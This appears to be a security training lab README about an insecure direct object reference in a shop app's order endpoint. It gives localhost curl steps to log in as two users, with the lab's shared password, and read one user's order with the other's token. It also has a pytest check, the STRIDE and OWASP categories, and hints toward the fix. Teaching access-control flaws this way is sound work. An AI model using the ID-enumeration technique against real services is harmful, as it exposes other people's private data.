# Lab 06: insecure direct object reference

## Scenario

The order detail endpoint retrieves an order by identifier without confirming ownership.

## How to reproduce

1. Create an order as one user.
2. Authenticate as another user.
3. Request the first user's order identifier.

```bash
pytest tests/security/test_06_idor.py
```

## Testing examples

Log in as both `alice` (order owner) and `bob` (other user), then place an order as `alice`:

```bash
ALICE_TOKEN=$(curl -s -X POST http://127.0.0.1:8000/auth/login \
  -H "Content-Type: application/json" \
  -d '{"username":"alice","password":"Shopper!Pass123"}' \
  | python -c "import sys, json; print(json.load(sys.stdin)['access_token'])")

BOB_TOKEN=$(curl -s -X POST http://127.0.0.1:8000/auth/login \
  -H "Content-Type: application/json" \
  -d '{"username":"bob","password":"Shopper!Pass123"}' \
  | python -c "import sys, json; print(json.load(sys.stdin)['access_token'])")

curl -s -X POST http://127.0.0.1:8000/cart/items \
  -H "Authorization: Bearer $ALICE_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"product_id":1,"quantity":1}'

ORDER_ID=$(curl -s -X POST http://127.0.0.1:8000/checkout \
  -H "Authorization: Bearer $ALICE_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{}' | python -c "import sys, json; print(json.load(sys.stdin)['order_id'])")
```

> **Note:** On Windows PowerShell, use `curl.exe` instead of `curl`.

### Example 1: Access another user's order by ID

```bash
curl -i -H "Authorization: Bearer $BOB_TOKEN" \
  "http://127.0.0.1:8000/orders/$ORDER_ID"
```

- **With vulnerability (`lab/06-idor`):** Returns `200 OK` with `alice`'s order details (`id`, `total`, `items`).
- **Without vulnerability (`main`):** Returns `404 Not Found` (`{"detail":"Order not found"}`).

### Example 2: Confirm owner access vs. non-owner isolation

```bash
curl -i -H "Authorization: Bearer $ALICE_TOKEN" \
  "http://127.0.0.1:8000/orders/$ORDER_ID"
```

- **Both branches:** `alice` receives `200 OK` with her own order. Only on the vulnerable branch can `bob` enumerate other numeric IDs (`1`, `2`, ...) and read them.

### Automated check

```bash
pytest tests/security/test_06_idor.py
```

- **With vulnerability:** Fails (attacker gets `200` instead of `404`).
- **Without vulnerability:** Passes.

## STRIDE category

Information disclosure.

## OWASP 2025 category

Broken access control.

## What fixed means

An authenticated user can retrieve only orders associated with their account.

## Hints

<details>
<summary>Hint 1</summary>

The lookup accepts an object identifier and a request user.

</details>

<details>
<summary>Hint 2</summary>

Ownership is an authorization decision.

</details>

<details>
<summary>Hint 3</summary>

Add the authenticated user's identifier to the database lookup.

</details>
